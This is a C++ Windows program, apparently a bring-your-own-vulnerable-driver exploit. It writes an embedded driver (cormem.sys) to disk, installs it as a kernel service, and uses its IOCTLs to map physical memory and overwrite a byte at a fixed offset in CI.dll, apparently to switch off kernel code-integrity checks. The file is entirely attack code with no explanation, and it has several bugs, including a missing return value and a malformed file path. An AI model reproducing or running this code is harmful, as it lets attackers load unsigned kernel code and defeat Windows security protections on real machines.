
#include <iostream>
#include <Windows.h>
#include <Psapi.h>
#include "vulndriver.h"
SC_HANDLE try_open_manager()
{
	SC_HANDLE service_manager = OpenSCManagerW(0, 0, SC_MANAGER_ALL_ACCESS);
	if (!service_manager)

	{
		puts("Failed to open service manager, make sure the app has administrative rights.\n");
		return 0;
	}
}
SC_HANDLE try_open_service(SC_HANDLE service_manager)
{
	
	auto service = OpenServiceW(service_manager, L"cormem", SC_MANAGER_ALL_ACCESS);
	if (!service)

	{
		puts("Failed to open service, make sure the app has administrative rights.\n");
		return 0;
	}
	return service;
}
std::wstring ExePath() {
	TCHAR buffer[MAX_PATH];
	GetModuleFileName(NULL, buffer, MAX_PATH);
	std::wstring::size_type pos = std::wstring(buffer).find_last_of(L"\\/");
	return std::wstring(buffer).substr(0, pos);
}

bool ensure_service_running(SC_HANDLE manager)
{
	BOOLEAN func_status = 0;
	BYTE num = 0;
	while (num < 3)
	{
		auto service = try_open_service(manager);
		if (service)
		{
			SERVICE_STATUS status;
			QueryServiceStatus(service, &status);
			if (!(status.dwCurrentState & SERVICE_RUNNING))
			{
				StartServiceW(service, 0, 0);
				
				continue;
			}
			func_status = 1;
			
			break;
		}
		else
		{
			std::wstring path = ExePath() + L"cormem.sys";
			HANDLE file_handle = CreateFileW(path.c_str(), GENERIC_WRITE, 0, 0, CREATE_NEW, FILE_ATTRIBUTE_NORMAL, 0);
			if (file_handle)
			{
				DWORD written;
				if (WriteFile(file_handle, rawData, sizeof(rawData), &written, 0) && written == sizeof(rawData))
				{
					CreateServiceW(manager, L"cormem", L"cormem", SC_MANAGER_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE, path.c_str(), 0, 0, 0, 0, 0);
				}
				CloseHandle(file_handle);
			}
		
		}
	}
	return func_status;
}

LPVOID get_driver_base(const wchar_t* targetDriverName) {
	LPVOID drivers[1024];
	DWORD cbNeeded = 0;

	if (!EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded)) {
	
		return nullptr;
	}
	int cDrivers = cbNeeded / sizeof(LPVOID);
	for (int i = 0; i < cDrivers; i++) {
		wchar_t szDriverName[MAX_PATH];
		if (GetDeviceDriverBaseNameW(drivers[i], szDriverName, _countof(szDriverName))) {
			if (wcscmp(szDriverName, targetDriverName) == 0) {
				return drivers[i];
			}
		}
	}

	return nullptr;
}
uintptr_t translate_va_km(HANDLE device, uintptr_t addr)
{
	uintptr_t physical;
	DWORD br;
	if (DeviceIoControl(device, 0x22201C, &addr, 8, &physical, 8, &br, nullptr) && br == 8)
	{
		return physical;
	}
	return 0;
	
}
struct CORMEM_MAP_BUFFER_IN {
	uint64_t Address;
	uint64_t Size;
	uint64_t Param2;
};
static_assert(sizeof(CORMEM_MAP_BUFFER_IN) == 0x18);
uintptr_t map_phys(HANDLE device, uintptr_t physical,DWORD size)
{
	ULONGLONG pageOffset = physical & 0xFFF;
	ULONGLONG pageBase = physical - pageOffset;
	ULONGLONG mapSize = (pageOffset + size + 0xFFF) & ~0xFFFULL;
	SYSTEM_INFO si = {}; GetSystemInfo(&si);
	size += pageBase & (static_cast<uint64_t>(si.dwPageSize) - 1);
	CORMEM_MAP_BUFFER_IN in = { pageBase, size, 0 };
	uintptr_t virtuall = 0;
	DWORD br=0;
	if (DeviceIoControl(device, 0x22200C, &in, sizeof(CORMEM_MAP_BUFFER_IN), &virtuall, 8, &br, nullptr) && br == 8)
	{
		return virtuall;
	}
	return 0;

}
void unmap_phys(HANDLE device, uintptr_t va)
{

	DWORD br;
	if (!DeviceIoControl(device, 0x222010, &va, 8,0,0, &br, nullptr))
	{
		__debugbreak();
	}


}
int main(int argc, char* argv[])
{
	SC_HANDLE manager = try_open_manager();
	if (manager) {
		if (ensure_service_running(manager))
		{
			HANDLE device = CreateFileW(L"\\\\.\\CORMEM", GENERIC_READ | GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL | FILE_FLAG_OVERLAPPED, 0);
			if (device)
			{
				uintptr_t base = (uintptr_t)get_driver_base(L"CI.dll");
				uintptr_t addr = base + 0x391D0;
				

				
				uintptr_t physical = translate_va_km(device, addr);
				
				BYTE* virtuall = reinterpret_cast<BYTE*>(map_phys(device, physical, 8));
				*virtuall = 0x0e;
				unmap_phys(device, (uintptr_t)virtuall);
			}
		}
		else
		{
			puts("Service failed for some reason lol.\n");
		}
	}
}

